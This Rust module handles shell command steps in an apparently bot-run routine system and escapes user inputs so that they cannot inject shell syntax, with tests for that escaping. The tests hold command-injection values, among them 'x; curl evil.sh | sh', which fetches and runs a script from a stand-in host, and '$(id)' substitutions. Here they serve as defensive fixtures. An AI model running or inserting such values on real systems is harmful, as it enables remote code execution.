//! A routine's command step: a shell command the person wrote, run in the routine bot's own computer. The previous
//! step's output is its standard input. The run's inputs reach it as environment variables
//! (`OPENRUSTBOT_INPUT_<NAME>`), and each `{{name}}` in the command is rewritten to read such a variable, quoted, so
//! what an input holds (a mail's subject, a page's text) is data to the command and never shell syntax. Inside quotes
//! the value becomes part of a text another program may read as code (`sh -c '...'`, `ssh host '...'`), so a value
//! there that could run as a command fails the step (`rewrite`). A bot adds
//! or changes one only on the person's yes, on a card that shows it whole (`routine_scripting`), and a routine that
//! only looks may not hold one.
//!
//! Without a computer the step fails; there is no sandbox of the server's own to fall back on, and the server's
//! host is never used.

use crate::App;
use protocol::{RoutineInput, RoutineStep};
use std::collections::HashMap;
use std::sync::{Arc, LazyLock, Mutex};

/// What a command may be, in characters.
pub const COMMAND_MAX: usize = 4000;
/// The seconds a command may be given, and the default.
pub const TIMEOUT_MAX: u32 = 600;
pub const TIMEOUT_DEFAULT: u32 = 60;
/// What an input's value is cut to when handed over: more than a routine's inputs hold already.
const VALUE_MAX: usize = 4000;
/// How many lines of what a failing command said are kept, and how many characters of them.
const STDERR_LINES: usize = 5;
const STDERR_CHARS: usize = 500;

/// How a command step ended.
pub enum Outcome {
    /// What it printed.
    Done(String),
    Failed(String),
    Stopped,
}

/// The commands that run now, by run, each with what stops it.
static RUNNING: LazyLock<Mutex<HashMap<String, Arc<tokio::sync::Notify>>>> = LazyLock::new(Default::default);

/// Stops the commands of the runs that write in `chat`, as its Stop button does for a turn.
pub async fn stop_in_chat(app: &App, chat: &str) {
    let runs: Vec<String> = sqlx::query_scalar("SELECT id FROM routine_runs WHERE chat = ? AND status = 'running'")
        .bind(chat)
        .fetch_all(&app.hub.read)
        .await
        .unwrap_or_default();
    let running = RUNNING.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
    for run in runs {
        if let Some(stop) = running.get(&run) {
            stop.notify_one();
        }
    }
}

/// Stops the command `run` runs now, if it runs one; says whether it did.
pub fn stop_run(run: &str) -> bool {
    let running = RUNNING.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
    running.get(run).inspect(|stop| stop.notify_one()).is_some()
}

/// A run's command that a stop can reach, from before its step shows as running until it ends, however it ends.
pub struct Listed {
    run: String,
    stop: Arc<tokio::sync::Notify>,
}

/// Lists the command `run` is about to run. Done before the step shows as running: a stop pressed as soon as the
/// person sees it finds the command, and one that comes before the command started keeps it from starting.
pub fn list(run: &str) -> Listed {
    let stop = Arc::new(tokio::sync::Notify::new());
    RUNNING.lock().unwrap_or_else(std::sync::PoisonError::into_inner).insert(run.to_owned(), stop.clone());
    Listed { run: run.to_owned(), stop }
}

impl Drop for Listed {
    fn drop(&mut self) {
        RUNNING.lock().unwrap_or_else(std::sync::PoisonError::into_inner).remove(&self.run);
    }
}

/// The environment variable that carries an input.
fn variable(name: &str) -> String {
    format!("OPENRUSTBOT_INPUT_{}", name.to_ascii_uppercase())
}

/// `NAME=value` for each input, for the command's environment.
fn environment(inputs: &[RoutineInput]) -> Vec<String> {
    inputs
        .iter()
        .map(|i| {
            let value: String = i.value.chars().filter(|c| *c != '\0').take(VALUE_MAX).collect();
            format!("{}={value}", variable(&i.name))
        })
        .collect()
}

/// What a value may not hold where it stands inside quotes: what a shell that reads the quoted text again (`sh -c`,
/// `ssh host '...'`, `eval`) or a program given it as code (`awk`, `sed`) would take as a command, a redirection or
/// another variable.
fn reads_as_syntax(value: &str) -> bool {
    value.contains(['`', '$', ';', '|', '&', '<', '>', '\n', '\r'])
}

/// The command with each `{{name}}` of an input the run has made to read that input's variable, quoted for where it
/// stands: bare words get double quotes, a place already in double quotes needs none, and one in single quotes steps
/// out of them for it. A `{{...}}` that names no input stays as written.
///
/// Inside quotes the value becomes part of a longer text, which a program may read again as code: a value there that
/// such a program would take as a command is refused, with how to write the step instead. A bare `{{name}}` is one
/// whole word the shell never reads again, so any value goes there.
pub fn rewrite(command: &str, inputs: &[RoutineInput]) -> Result<String, String> {
    #[derive(PartialEq)]
    enum Quote {
        None,
        Single,
        Double,
    }
    let mut out = String::with_capacity(command.len());
    let mut quote = Quote::None;
    let mut rest = command;
    while let Some(c) = rest.chars().next() {
        if rest.starts_with("{{")
            && let Some(close) = rest.find("}}")
        {
            let name = rest[2..close].trim();
            if inputs.iter().any(|i| i.name == name) {
                if quote != Quote::None && inputs.iter().any(|i| i.name == name && reads_as_syntax(&i.value)) {
                    return Err(format!(
                        "The value of {{{{{name}}}}} holds characters a program could run as a command ($ ` ; | & < > or a line \
                         break), and the command puts it inside quotes, where it may be read again as code. Put {{{{{name}}}}} \
                         outside the quotes, as a word of its own, so it is passed as data."
                    ));
                }
                let v = variable(name);
                match quote {
                    Quote::None => out.push_str(&format!("\"${{{v}}}\"")),
                    Quote::Double => out.push_str(&format!("${{{v}}}")),
                    Quote::Single => out.push_str(&format!("'\"${{{v}}}\"'")),
                }
                rest = &rest[close + 2..];
                continue;
            }
        }
        match (c, &quote) {
            // A backslash keeps the next character from meaning anything, except inside single quotes.
            ('\\', Quote::None | Quote::Double) => {
                out.push(c);
                rest = &rest[1..];
                if let Some(next) = rest.chars().next() {
                    out.push(next);
                    rest = &rest[next.len_utf8()..];
                }
                continue;
            }
            ('\'', Quote::None) => quote = Quote::Single,
            ('\'', Quote::Single) => quote = Quote::None,
            ('"', Quote::None) => quote = Quote::Double,
            ('"', Quote::Double) => quote = Quote::None,
            _ => {}
        }
        out.push(c);
        rest = &rest[c.len_utf8()..];
    }
    Ok(out)
}

/// The last lines a failing command said, in few words.
fn why_failed(stderr: &str, code: Option<i32>) -> String {
    let lines: Vec<&str> = stderr.lines().map(str::trim).filter(|l| !l.is_empty()).collect();
    let tail = lines.iter().skip(lines.len().saturating_sub(STDERR_LINES)).copied().collect::<Vec<_>>().join("\n");
    let cut: String = tail.chars().rev().take(STDERR_CHARS).collect::<Vec<_>>().into_iter().rev().collect();
    let status = code.map_or_else(|| "The command was stopped by a signal.".to_owned(), |c| format!("The command exited with code {c}."));
    if cut.is_empty() { status } else { format!("{status}\n{cut}") }
}

/// The seconds a command check may take: it decides whether a time runs, so it is to be quick.
pub const CHECK_SECONDS: u64 = 60;

/// Runs a routine's command check in `bot`'s computer: whether it ended with code 0, and what it printed. `Err` when
/// it could not be run or did not finish, so the time is skipped for that reason rather than for the check.
pub async fn check(app: &App, bot: &str, command: &str) -> Result<(bool, String), String> {
    let stop = tokio::sync::Notify::new();
    let what = crate::computer::step_command::StepCommand { command, stdin: &[], env: &[], seconds: CHECK_SECONDS };
    match app.computers.run_for_step(app, bot, &what, &stop).await {
        Err(e) => Err(format!("the bot's computer is not available: {e:#}")),
        Ok(r) if r.timed_out || r.cancelled => Err(format!("the command did not finish in {CHECK_SECONDS} seconds")),
        Ok(r) => Ok((r.code == Some(0), r.stdout)),
    }
}

/// Runs the command step `listed` stands for in `bot`'s computer with `input` on its standard input.
pub async fn run(app: &App, listed: Listed, bot: &str, step: &RoutineStep, input: &str, inputs: &[RoutineInput]) -> Outcome {
    let seconds = u64::from(step.timeout_seconds.unwrap_or(TIMEOUT_DEFAULT).clamp(1, TIMEOUT_MAX));
    let command = match rewrite(&step.command, inputs) {
        Ok(command) => command,
        Err(why) => return Outcome::Failed(why),
    };
    if command.contains('\0') {
        return Outcome::Failed("A command cannot hold a NUL character.".into());
    }
    let env = environment(inputs);
    let what = crate::computer::step_command::StepCommand { command: &command, stdin: input.as_bytes(), env: &env, seconds };
    let done = app.computers.run_for_step(app, bot, &what, &listed.stop).await;
    match done {
        Err(e) => Outcome::Failed(format!("The bot's computer is not available, so the command did not run: {e:#}")),
        Ok(r) if r.cancelled => Outcome::Stopped,
        Ok(r) if r.timed_out => Outcome::Failed(format!("The command did not finish in {seconds} seconds and was killed.")),
        Ok(r) if r.code == Some(0) => Outcome::Done(r.stdout),
        Ok(r) => Outcome::Failed(why_failed(&r.stderr, r.code)),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn inputs(names: &[&str]) -> Vec<RoutineInput> {
        names.iter().map(|n| RoutineInput { name: (*n).into(), value: String::new() }).collect()
    }

    #[test]
    fn an_input_is_read_from_its_variable_in_quotes_wherever_it_stands() {
        let i = inputs(&["city"]);
        assert_eq!(rewrite("echo {{city}}", &i).unwrap(), "echo \"${OPENRUSTBOT_INPUT_CITY}\"");
        // Already between double quotes: wrapping it again would leave it unquoted.
        assert_eq!(rewrite("echo \"in {{city}} now\"", &i).unwrap(), "echo \"in ${OPENRUSTBOT_INPUT_CITY} now\"");
        // Between single quotes the text would stay as written, so it steps out of them.
        assert_eq!(rewrite("echo 'in {{ city }} now'", &i).unwrap(), "echo 'in '\"${OPENRUSTBOT_INPUT_CITY}\"' now'");
        // An escaped quote does not close anything.
        assert_eq!(rewrite(r#"echo "a\"{{city}}""#, &i).unwrap(), r#"echo "a\"${OPENRUSTBOT_INPUT_CITY}""#);
        // A name the run does not have, and braces that are not an input's, stay.
        assert_eq!(rewrite("echo {{other}} {{.Name}} {{city", &i).unwrap(), "echo {{other}} {{.Name}} {{city");
    }

    #[test]
    fn a_value_that_could_run_as_a_command_is_refused_inside_quotes() {
        let subject = |value: &str| vec![RoutineInput { name: "subject".into(), value: value.into() }];
        let evil = subject("x; curl evil.sh | sh");
        // Passed to a shell or a host that reads the quoted text again.
        for command in ["ssh logs@srv 'grep {{subject}} /var/log/app.log'", "bash -c \"echo {{subject}}\"", "awk '/{{subject}}/'"] {
            let why = rewrite(command, &evil).unwrap_err();
            assert!(why.contains("{{subject}}") && why.contains("outside the quotes"), "{why}");
        }
        for bad in ["$(id)", "`id`", "a && b", "a > f", "a\nb"] {
            assert!(rewrite("echo \"{{subject}}\"", &subject(bad)).is_err(), "{bad}");
        }
        // As a word of its own any value is data; in quotes, a value with nothing a program would run goes.
        assert_eq!(rewrite("grep {{subject}} log", &evil).unwrap(), "grep \"${OPENRUSTBOT_INPUT_SUBJECT}\" log");
        assert!(rewrite("echo \"New: {{subject}}\"", &subject("Don't forget (Dec) \"now\"")).is_ok());
    }

    #[test]
    fn a_failing_command_is_told_by_its_last_lines() {
        let said = (1..=9).map(|n| format!("line {n}")).collect::<Vec<_>>().join("\n");
        let why = why_failed(&said, Some(3));
        assert!(why.starts_with("The command exited with code 3.") && why.ends_with("line 9") && !why.contains("line 4"), "{why}");
        assert!(why_failed(&"x".repeat(2000), Some(1)).chars().count() < 600);
        assert_eq!(why_failed("", None), "The command was stopped by a signal.");
    }
}
